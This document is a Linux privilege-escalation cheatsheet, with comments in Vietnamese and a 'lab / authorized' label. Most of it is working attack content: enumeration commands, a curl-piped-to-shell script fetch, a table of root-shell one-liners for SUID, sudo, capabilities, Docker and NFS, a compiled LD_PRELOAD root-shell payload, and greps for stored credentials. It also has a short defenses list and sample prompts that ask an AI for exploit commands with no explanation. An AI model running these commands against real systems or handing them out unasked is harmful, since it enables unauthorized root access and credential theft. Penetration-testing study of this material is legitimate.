# 19 — Linux Privilege Escalation Cheatsheet (lab / authorized)

## 1. Quick enum on a low-priv shell

```bash
id; uname -a; cat /etc/os-release; hostname; ip a; sudo -n -l 2>&1
# script tự động (upload nếu có mạng nội bộ, không cần internet)
curl -fsSL http://10.10.10.1/linpeas.sh | sh          # lab network
./LinEnum.sh -s -k keyword -r report ; ./lse.sh -l 2
./pspy64 -pf -i 1000                                    # xem cron/process định kỳ (không cần root)
# tay: user, home, SUID, cron, cap, sudo, writable
cat /etc/passwd | grep -v nologin; ls -la /home /tmp /var/tmp; cat ~/.bash_history 2>/dev/null
find / -perm -4000 -type f 2>/dev/null; find / -perm -2000 -type f 2>/dev/null
getcap -r / 2>/dev/null
cat /etc/crontab; ls -la /etc/cron.*; crontab -l 2>/dev/null; cat /var/spool/cron/crontabs/* 2>/dev/null
sudo -l 2>/dev/null; find / -writable -type d 2>/dev/null | grep -vE '^/(proc|sys|dev)' | head -40
env; cat /proc/self/environ 2>/dev/null | tr '\0' '\n'
```

## 2. Classic escalation paths

| Vector | Check | Exploitation (lab) |
|---|---|---|
| **SUID/SGID** | `find / -perm -4000 -type f` → match against GTFOBins | `bash -p` if bash is SUID / `find . -exec /bin/sh -p \; -quit` (SUID find) / `nmap --interactive` (old), `vim -c ':!sh'`, `python3 -c 'import os; os.system("/bin/sh")'` |
| **sudo -l** | `sudo -l` → NOPASSWD, wildcards, `(ALL, !root)` | `sudo vim -c ':!/bin/sh'`; `sudo env /bin/sh`; `sudo find / -exec /bin/sh \;`; `sudo tar -cf /dev/null /dev/null --checkpoint=1 --checkpoint-action=exec=/bin/sh`; LD_PRELOAD if `env_keep+=LD_PRELOAD` |
| **Capabilities** | `getcap -r /` | `cap_setuid+ep` on python → `python3 -c 'import os; os.setuid(0); os.system("/bin/sh")'`; `cap_dac_read_search` reads `/etc/shadow` |
| **Cron** | `pspy`, `crontab -l`, `/etc/cron.*`, `/var/spool/cron` | world-writable cron file/script → edit it; PATH hijack if cron calls a command without a path; tar wildcard (checkpoint-action) |
| **PATH** | script calls bare commands + an earlier PATH dir is writable | drop a same-named binary in the writable dir |
| **NFS** | `cat /etc/exports` (from the attacker box: `showmount -e <ip>`) | `no_root_squash`: mount from the attacker box, create a SUID bash with `chmod +s` → runs on the victim |
| **Kernel** | `uname -a`, `searchsploit linux kernel <ver>` | DirtyPipe (5.8–5.16), DirtyCow (old), PwnKit (pkexec) — try in the lab first |
| **Docker/LXD** | `docker ps`, `id` in the docker group, socket `/var/run/docker.sock` | `docker run -v /:/mnt alpine chroot /mnt sh`; LXD container `security.privileged=true` + host mount |
| **Leftover creds** | `~/.ssh/id_rsa`, `~/.aws/credentials`, `*.git-credentials`, DB configs, `/var/backups`, `/opt` | use the keys/configs you find; grep the disk for `password`: `grep -rIl 'pass' /var /opt /srv 2>/dev/null` |
| **Writable service** | writable systemd unit/path, `.service` in `/etc/systemd/system` | edit `ExecStart` → wait for reload/reboot; `systemctl edit` if permitted |
| **Logrotate** | `/etc/logrotate.d/*` writable or script | `postrotate` runs as root; or writable `/var/log` + logrotate `su` |
| **Python/Node module** | world-writable site-packages/global node_modules | add `sitecustomize.py` / an `os.py` shim module |

## 3. Special sudo env

```bash
sudo -l    # để ý: env_keep += LD_PRELOAD / LD_LIBRARY_PATH, SETENV, NOPASSWD: /bin/less, !root
# LD_PRELOAD
cat > /tmp/x.c <<'EOF'
#include <stdio.h>
__attribute__((constructor)) void p(){ setgid(0); setuid(0); system("/bin/sh"); }
EOF
gcc -fPIC -shared -o /tmp/x.so /tmp/x.c
sudo LD_PRELOAD=/tmp/x.so <allowed_cmd>
# wildcard sudo: sudo /bin/cat /var/log/*  -> tạo file tên '/var/log/../../tmp/x'? không — dùng wildcard inject '--role=...' nếu lệnh nhận option
```

- Quick GTFOBins lookup: `curl -s https://gtfobins.github.io/gtfobins/<bin>/ | grep -i sudo -A2`.

## 4. Tools & labs

- **Tools:** linpeas, LinEnum, lse, pspy, linux-exploit-suggester, searchsploit, GTFOBins, PEASS-ng, traitor, metasploit (lab only).
- **Labs:** TryHackMe (Linux privesc path), HackTheBox retired Linux boxes, VulnHub (Kioptrix, Bob, Stapler), OverTheWire, pwn.college.

## 5. Defenses

1. Patch kernel + packages; periodic SUID baseline: `find / -perm -4000` saved to an allowlist.
2. Least privilege: no wildcard/NOPASSWD sprawl in `sudoers`; no `env_keep=LD_PRELOAD`; audit with `sudo -l`.
3. Capabilities allowlist; drop unused caps; no `privileged` containers, no careless docker.sock mounts.
4. File permissions: `/etc/cron.*`, systemd units, `/opt` scripts root-only; NFS `root_squash`; no broad exports.
5. Secrets: no keys in home/plain text; passphrase-protected SSH keys + agent, vault; rotate.
6. Monitoring: auditd `execve` for odd users, detect `pspy`-like? no — alert on anomalies: new processes run from `/tmp`, new SUID files, crontab/systemd edits, off-hours logins.
7. Egress: block internet from servers except the model/allowlist — many privesc payloads need external downloads (note for pentests).

## 6. Sample prompts for GAUGE

```
Mình có shell user www-data trên lab, chưa root. Viết checklist bash tự động:
id, uname, sudo -l, find SUID/SGID/capabilities, cron, thư mục writable,
lưu output ra /tmp/enum.txt. Kết thúc bằng lệnh gợi ý đường leo thang phù hợp.
```

```
Từ output linpeas, tôi thấy SUID /usr/bin/find và sudo NOPASSWD: /usr/bin/vim.
Viết từng lệnh khai thác cụ thể, kèm lệnh kiểm tra đã root, không giải thích.
```
